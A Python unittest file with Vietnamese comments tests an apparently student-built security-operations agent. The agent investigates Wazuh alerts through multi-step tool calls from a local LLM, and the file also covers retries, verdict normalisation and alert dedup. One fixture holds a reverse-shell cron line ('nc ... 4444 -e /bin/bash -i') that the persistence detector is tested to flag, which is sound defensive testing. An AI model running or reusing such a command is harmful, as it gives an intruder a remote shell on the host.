#!/usr/bin/env python3
"""
tests/test_react_multistep.py - Kiểm thử nâng cấp Tuần 7-8 theo góp ý Giảng viên:
1. MAX_STEPS mặc định >= 3 (không bị khóa ở 1 bước gọi tool).
2. Prompt KHÔNG cấm suy luận; yêu cầu tường minh trường "thought" và kiểm chứng đa công cụ.
3. Vòng lặp ReAct thực thi gọi nhiều công cụ bổ trợ (2-3 tools) trước khi kết luận.
4. ReAct Guard nhắc nhở nếu mô hình định kết luận quá sớm (< MIN_STEPS).
5. requirements.txt không còn phụ thuộc thừa 'google-genai'.
6. Báo cáo HTML (notifier.build_alert_html) hiển thị đầy đủ chuỗi ReAct đa bước.
"""

import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

ROOT_DIR = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from core import agent
from integrations.notifier import build_alert_html


class _ScriptedMultiToolClient:
    """Mock LLM trả về chuỗi ReAct có suy luận và gọi nhiều công cụ."""

    def __init__(self, responses):
        self.responses = list(responses)
        self.model = "qwen3:4b (test)"
        self.last_model_used = self.model
        self.calls = 0

    def generate(self, system, user):
        idx = min(self.calls, len(self.responses) - 1)
        self.calls += 1
        return self.responses[idx]


class TestReactMultiStepUpgrade(unittest.TestCase):

    def test_requirements_no_google_genai(self):
        req_text = (ROOT_DIR / "requirements.txt").read_text(encoding="utf-8").lower()
        self.assertNotIn("google-genai", req_text)
        self.assertIn("httpx", req_text)

    def test_default_steps_and_prompt_allows_reasoning(self):
        self.assertGreaterEqual(agent.MAX_STEPS, 3)
        self.assertGreaterEqual(agent.MIN_STEPS, 2)
        prompt_lower = agent.SYSTEM_PROMPT.lower()
        self.assertNotIn("do not output <think> tags or chain-of-thought", prompt_lower)
        self.assertIn("react", prompt_lower)
        self.assertIn('"thought"', agent.SYSTEM_PROMPT)

    def test_multistep_react_calls_multiple_tools_before_concluding(self):
        responses = [
            {
                "thought": "Bước 1: Cần tra cứu lịch sử Wazuh để xác minh tần suất tấn công từ IP 198.51.100.10.",
                "action": "call_tool",
                "tool": "query_wazuh_history",
                "args": {"src_ip": "198.51.100.10", "lines": 200},
                "reason": "Kiểm tra lịch sử cảnh báo",
            },
            {
                "thought": "Bước 2: Lịch sử có 6 sự kiện đáng ngờ. Cần đối chiếu tài khoản và nhóm sudo với baseline.",
                "action": "call_tool",
                "tool": "inspect_user_changes",
                "args": {},
                "reason": "Kiểm tra tài khoản ngoài baseline",
            },
            {
                "thought": "Bước 3: Phát hiện user lạ backdoor_tmp. Cần kiểm tra tiến trình xem có reverse shell không.",
                "action": "call_tool",
                "tool": "inspect_active_processes",
                "args": {"limit": 10},
                "reason": "Kiểm tra tiến trình độc hại",
            },
            {
                "thought": "Tổng hợp cả 3 nguồn công cụ xác nhận xâm nhập kèm backdoor và reverse shell.",
                "action": "conclude",
                "verdict": "malicious_activity_likely",
                "severity": "critical",
                "confidence": "high",
                "summary": "Tấn công nhiều bước kèm tài khoản backdoor và reverse shell.",
                "evidence": ["Lịch sử Wazuh 6 sự kiện", "User lạ backdoor_tmp", "Reverse shell cổng 4444"],
                "missing_data": [],
                "recommended_actions": ["Chặn IP 198.51.100.10", "Xóa tài khoản backdoor_tmp"],
            },
        ]

        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {"total_matched_events": 6}},
            "inspect_user_changes": lambda **kw: {"tool": "inspect_user_changes", "status": "ok", "data": {"unexpected_users": ["backdoor_tmp"]}},
            "inspect_active_processes": lambda **kw: {"tool": "inspect_active_processes", "status": "ok", "data": {"suspicious_processes": [{"flag": "reverse_shell"}]}},
        }
        alert = {"rule": "wazuh_rule_5402", "severity_hint": "critical", "src_ip": "198.51.100.10", "summary": "Test multi-step"}

        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate(alert, client=_ScriptedMultiToolClient(responses), verbose=False)
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig

        self.assertEqual(run["tool_calls"], 3)
        self.assertEqual(run["tools_used"], ["query_wazuh_history", "inspect_user_changes", "inspect_active_processes"])
        self.assertEqual(len(run["reasoning_trace"]), 4)
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")

        html = build_alert_html(alert, run, {"action": "block_ip", "status": "blocked", "target_ip": "198.51.100.10"})
        self.assertIn("Chuỗi Điều Tra ReAct Đa Bước (3 lần gọi Tool)", html)
        self.assertIn("inspect_user_changes", html)
        self.assertIn("inspect_active_processes", html)

    def test_premature_conclusion_nudges_for_second_tool(self):
        responses = [
            {
                "thought": "Gọi công cụ đầu tiên kiểm tra lịch sử.",
                "action": "call_tool",
                "tool": "query_wazuh_history",
                "args": {"src_ip": "198.51.100.20"},
                "reason": "Xem lịch sử",
            },
            {
                "thought": "Định kết luận sớm sau 1 tool.",
                "action": "conclude",
                "verdict": "suspicious_needs_more_data",
                "severity": "medium",
                "confidence": "low",
                "summary": "Kết luận sớm",
                "evidence": ["1 tool"],
                "missing_data": [],
                "recommended_actions": [],
            },
            {
                "thought": "Kiểm chứng thêm cấu hình SSH theo yêu cầu đa nguồn.",
                "action": "call_tool",
                "tool": "check_ssh_config",
                "args": {},
                "reason": "Kiểm tra cấu hình SSH",
            },
            {
                "thought": "Đã đủ 2 công cụ độc lập để kết luận.",
                "action": "conclude",
                "verdict": "malicious_activity_likely",
                "severity": "high",
                "confidence": "high",
                "summary": "Đã xác minh qua 2 công cụ.",
                "evidence": ["Lịch sử Wazuh", "SSH config PasswordAuthentication=yes"],
                "missing_data": [],
                "recommended_actions": ["Chặn IP 198.51.100.20"],
            },
        ]

        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {"total_matched_events": 10}},
            "check_ssh_config": lambda **kw: {"tool": "check_ssh_config", "status": "ok", "data": {"passwordauthentication": "yes"}},
        }
        alert = {"rule": "wazuh_rule_5712", "severity_hint": "high", "src_ip": "198.51.100.20", "summary": "Test nudge"}

        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate(alert, client=_ScriptedMultiToolClient(responses), verbose=False, max_steps=3, min_steps=2)
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig

        self.assertEqual(run["tool_calls"], 2)
        self.assertEqual(run["tools_used"], ["query_wazuh_history", "check_ssh_config"])
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")

    def test_truncated_json_conclusion_is_retried(self):
        """Khi kết luận bị cắt cụt (LLMError do JSON lỗi), agent phải yêu cầu trả lời lại thay vì rơi về insufficient_data."""
        from core.llm_client import LLMError

        class _FlakyClient(_ScriptedMultiToolClient):
            def generate(self, system, user):
                self.calls += 1
                if self.calls in (1, 2):
                    tool = "query_wazuh_history" if self.calls == 1 else "check_ssh_config"
                    return {"thought": "gọi tool", "action": "call_tool", "tool": tool, "args": {}, "reason": "x"}
                if self.calls == 3:
                    raise LLMError("Gọi mô hình Local (qwen3:4b) thất bại sau 2 lần: Unterminated string")
                return {
                    "thought": "Tổng hợp ngắn.", "action": "conclude", "verdict": "malicious_activity_likely",
                    "severity": "high", "confidence": "high", "summary": "OK", "evidence": ["a"],
                    "missing_data": [], "recommended_actions": [],
                }

        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {}},
            "check_ssh_config": lambda **kw: {"tool": "check_ssh_config", "status": "ok", "data": {}},
        }
        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate({"rule": "x", "src_ip": "198.51.100.30"}, client=_FlakyClient([]), verbose=False, max_steps=2, min_steps=2)
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertFalse(run["conclusion"].get("fallback", False))
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")

    def test_conclusion_missing_optional_missing_data_succeeds(self):
        responses = [
            {"thought": "B1", "action": "call_tool", "tool": "query_wazuh_history", "args": {}, "reason": "r1"},
            {"thought": "B2", "action": "call_tool", "tool": "check_ssh_config", "args": {}, "reason": "r2"},
            {"thought": "B3", "action": "call_tool", "tool": "inspect_cron_persistence", "args": {}, "reason": "r3"},
            {
                "thought": "Phát hiện cron backdoor.",
                "action": "conclude",
                "verdict": "malicious_activity_likely",
                "severity": "critical",
                "confidence": "high",
                "summary": "Tìm thấy /etc/cron.d/backdoor.",
                "evidence": ["/etc/cron.d/backdoor"],
                "recommended_actions": ["Xóa tệp backdoor"],
            },
        ]
        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {}},
            "check_ssh_config": lambda **kw: {"tool": "check_ssh_config", "status": "ok", "data": {}},
            "inspect_cron_persistence": lambda **kw: {"tool": "inspect_cron_persistence", "status": "ok", "data": {"suspicious_cron_jobs": [{"source": "/etc/cron.d/backdoor"}]}},
        }
        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate({"rule": "wazuh_rule_5402", "src_ip": "198.51.100.40"}, client=_ScriptedMultiToolClient(responses), verbose=False)
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertFalse(run["conclusion"].get("fallback", False))
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")
        self.assertEqual(run["conclusion"]["missing_data"], [])

    def test_conclusion_without_action_key_when_must_conclude_succeeds(self):
        responses = [
            {"thought": "B1", "action": "call_tool", "tool": "query_wazuh_history", "args": {}, "reason": "r1"},
            {"thought": "B2", "action": "call_tool", "tool": "check_ssh_config", "args": {}, "reason": "r2"},
            {
                "thought": "Tổng hợp đủ bằng chứng.",
                "verdict": "malicious_activity_likely",
                "severity": "high",
                "confidence": "high",
                "summary": "Brute force xác nhận.",
                "evidence": ["e1"],
                "missing_data": [],
                "recommended_actions": ["Chặn IP"],
            },
        ]
        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {}},
            "check_ssh_config": lambda **kw: {"tool": "check_ssh_config", "status": "ok", "data": {}},
        }
        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate({"rule": "wazuh_rule_5402", "src_ip": "198.51.100.41"}, client=_ScriptedMultiToolClient(responses), verbose=False, max_steps=2, min_steps=2)
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertFalse(run["conclusion"].get("fallback", False))
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")

    def test_inspect_cron_persistence_puts_suspicious_first(self):
        from telemetry import tools as tel_tools

        def fake_cmd(cmd):
            if "/etc/crontab" in cmd:
                return ("SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", "")
            if "/etc/cron.d/*" in cmd:
                return (
                    "==> /etc/cron.d/backdoor <==\n"
                    "* * * * * root nc 192.168.56.10 4444 -e /bin/bash -i\n",
                    "",
                )
            return ("", "")

        with patch.object(tel_tools, "run_fixed_command", side_effect=fake_cmd):
            res = tel_tools.inspect_cron_persistence()
        self.assertEqual(res["status"], "ok")
        self.assertEqual(list(res["data"].keys())[0], "suspicious_cron_jobs")
        self.assertTrue(any(j["source"] == "/etc/cron.d/backdoor" for j in res["data"]["suspicious_cron_jobs"]))

    def test_ollama_connection_error_reports_real_reason_in_fallback(self):
        from core.llm_client import LLMError

        class _OfflineClient(_ScriptedMultiToolClient):
            def generate(self, system, user):
                self.calls += 1
                raise LLMError("Không thể kết nối đến máy chủ Ollama tại 'http://127.0.0.1:11434/api/chat'.")

        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                run = agent.investigate(
                    {"rule": "wazuh_rule_5402", "src_ip": "198.51.100.42"},
                    client=_OfflineClient([]),
                    verbose=False,
                )
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertEqual(run["tool_calls"], 0)
        self.assertTrue(run["conclusion"].get("fallback", False))
        self.assertIn("Không thể kết nối đến máy chủ Ollama", run["conclusion"]["summary"])
        self.assertNotIn("giới hạn bước cho phép", run["conclusion"]["summary"])

    def test_conclusion_verdict_synonym_normalized(self):
        responses = [
            {"thought": "B1", "action": "call_tool", "tool": "query_wazuh_history", "args": {}, "reason": "r1"},
            {"thought": "B2", "action": "call_tool", "tool": "check_ssh_config", "args": {}, "reason": "r2"},
            {
                "thought": "Có tấn công rõ ràng.",
                "action": "conclude",
                "verdict": "likely_malicious",
                "severity": "warning",
                "confidence": "high",
                "summary": "Xác nhận tấn công.",
                "evidence": ["e1"],
                "missing_data": [],
                "recommended_actions": ["Chặn IP"],
            },
        ]
        mock_tools = {
            "query_wazuh_history": lambda **kw: {"tool": "query_wazuh_history", "status": "ok", "data": {}},
            "check_ssh_config": lambda **kw: {"tool": "check_ssh_config", "status": "ok", "data": {}},
        }
        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                with patch.dict("core.agent.TOOLS", mock_tools, clear=False):
                    run = agent.investigate(
                        {"rule": "wazuh_rule_5402", "src_ip": "198.51.100.43"},
                        client=_ScriptedMultiToolClient(responses),
                        verbose=False,
                        max_steps=2,
                        min_steps=2,
                    )
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertFalse(run["conclusion"].get("fallback", False))
        self.assertEqual(run["conclusion"]["verdict"], "malicious_activity_likely")
        self.assertEqual(run["conclusion"]["severity"], "medium")

    def test_build_system_prompt_only_replaces_step_limit(self):
        p5 = agent.build_system_prompt(5)
        self.assertIn("2 to 5 complementary tools", p5)
        self.assertIn("3. EXPLICIT REACT REASONING", p5)  # số thứ tự quy tắc không bị thay nhầm


class TestListenerDedup(unittest.TestCase):

    def _payload(self, alert_id, ip="198.51.100.50"):
        return {
            "id": alert_id,
            "timestamp": "2026-12-04T10:00:00+00:00",
            "rule": {"id": "5760", "level": 5, "description": "sshd: Authentication failed."},
            "agent": {"id": "001", "name": "lab", "ip": "192.168.56.101"},
            "data": {"srcip": ip, "dstuser": "ubuntu"},
            "full_log": f"sshd[1]: Failed password for ubuntu from {ip} port 5000 ssh2",
        }

    def test_duplicate_wazuh_alert_id_is_dropped(self):
        from integrations.wazuh_listener import WazuhWebhookManager
        with tempfile.TemporaryDirectory() as tmpdir:
            orig = os.environ.get("SOC_RUNS_DIR")
            os.environ["SOC_RUNS_DIR"] = tmpdir
            try:
                mgr = WazuhWebhookManager(auto_block=True, test_mode=True, async_ai=True)
                first = mgr.process_wazuh_alert(self._payload("1795284150.60302"))
                second = mgr.process_wazuh_alert(self._payload("1795284150.60302"))
            finally:
                if orig is None:
                    os.environ.pop("SOC_RUNS_DIR", None)
                else:
                    os.environ["SOC_RUNS_DIR"] = orig
        self.assertNotEqual(first.get("reason"), "duplicate wazuh alert id")
        self.assertEqual(second.get("reason"), "duplicate wazuh alert id")
        self.assertEqual(mgr.total_duplicates_dropped, 1)

    def test_superseded_ai_job_is_skipped(self):
        from integrations.wazuh_listener import WazuhWebhookManager
        mgr = WazuhWebhookManager(auto_block=True, test_mode=True, async_ai=True)
        mgr._latest_ai_seq_by_ip["198.51.100.60"] = 5
        old_job = {"seq": 3, "mode": "post_containment", "alert": {"src_ip": "198.51.100.60", "wazuh": {}},
                   "correlation": {"correlated_ip": "198.51.100.60"}, "response_info": {}}
        with patch("integrations.wazuh_listener.investigate") as mock_inv:
            mgr._execute_ai_job(old_job)
        mock_inv.assert_not_called()


if __name__ == "__main__":
    unittest.main()
